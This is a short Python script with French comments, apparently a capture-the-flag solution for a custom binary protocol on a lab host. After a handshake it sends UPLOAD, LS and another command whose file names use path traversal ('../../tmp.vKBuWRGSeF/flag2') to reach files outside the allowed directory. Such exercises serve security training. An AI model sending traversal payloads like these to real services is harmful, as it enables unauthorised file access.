import socket

HOST = "127.17.0.1"
PORT = 2505

#s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

with socket.create_connection((HOST, PORT), timeout=3000.0) as s:

    s.connect((HOST, PORT))
    
    #Handshake
    s.sendall(bytes([0x04,0xf0,0x0d,0xba,0xbe]))
    rep = s.recv(4096)
    print("Réponse du serveur:", rep)

    # Commande HELP
    payload = bytes([0x01,0x07,0x00,0x06])+b"UPLOAD"
    s.sendall(payload)

    rep = s.recv(4096)
    print("Réponse du serveur:", rep)

    # UPLOAD
    data = ".././. archive.zip"
    nb_octets = len(data.encode("utf-8"))
    payload = bytes([0x01,0x04,0x00])+nb_octets.to_bytes(1, "big")+data.encode("utf-8")
    s.sendall(payload)

    # LS
    data = "../../tmp.vKBuWRGSeF/flag2"
    nb_octets = len(data.encode("utf-8"))
    payload = bytes([0x01,0x02,0x00])+nb_octets.to_bytes(1, "big")+data.encode("utf-8")
    s.sendall(payload)

    rep = s.recv(4096)
    print("Réponse du serveur:", rep)


    # Autre commande
    data = ".././notes.txt.eUfX4A"
    nb_octets = len(data.encode("utf-8"))
    payload = bytes([0x01,0x03,0x00])+nb_octets.to_bytes(1, "big")+data.encode("utf-8")
    s.sendall(payload)

    rep = s.recv(4096)

    print("Réponse du serveur:", rep)
    